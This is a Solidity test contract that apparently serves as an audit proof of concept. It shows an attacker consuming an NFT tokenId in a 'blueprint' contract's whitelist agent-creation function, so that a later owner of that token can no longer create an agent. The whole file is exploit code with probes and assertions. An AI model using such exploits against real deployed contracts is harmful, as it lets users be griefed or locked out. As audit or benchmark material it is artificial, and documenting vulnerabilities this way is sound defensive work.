// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L00b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        address alice = address(0xA11CE1);
        address carol = address(0xCA201);
        address bob = address(0xB0B);

        _attacker(alice);

        // Normal owner configuration: set the NFT contract and whitelist users.
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(alice);
        blueprint.addWhitelistAddress(carol);
        blueprint.addWhitelistAddress(bob);

        nft.mint(alice, 4);
        nft.mint(carol, 5);

        // Before probe: Carol (ordinary whitelisted user) creates an agent with tokenId 5.
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            bytes32(uint256(1)), "proposal", address(0), "url", uint256(5)
        );
        vm.startPrank(carol);
        bool okBefore = _probe("whitelistCreateAgent", address(blueprint), dataBefore);
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        // Alice (attacker) consumes tokenId 4, marking nftTokenIdMap[4] = Pickup.
        vm.startPrank(alice);
        blueprint.createAgentWithWhitelistUsers(bytes32(uint256(2)), "proposal", address(0), "url", 4);
        vm.stopPrank();

        // Bob acquires tokenId 4 (mint simulates NFT transfer; MockERC721.transferFrom is a no-op).
        nft.mint(bob, 4);

        // After probe: Bob (ordinary whitelisted user) owns tokenId 4 but cannot create an agent.
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            bytes32(uint256(3)), "proposal", address(0), "url", uint256(4)
        );
        vm.startPrank(bob);
        bool okAfter = _probe("whitelistCreateAgent", address(blueprint), dataAfter);
        vm.stopPrank();
        assertFalse(okAfter, "after probe should revert");
    }
}
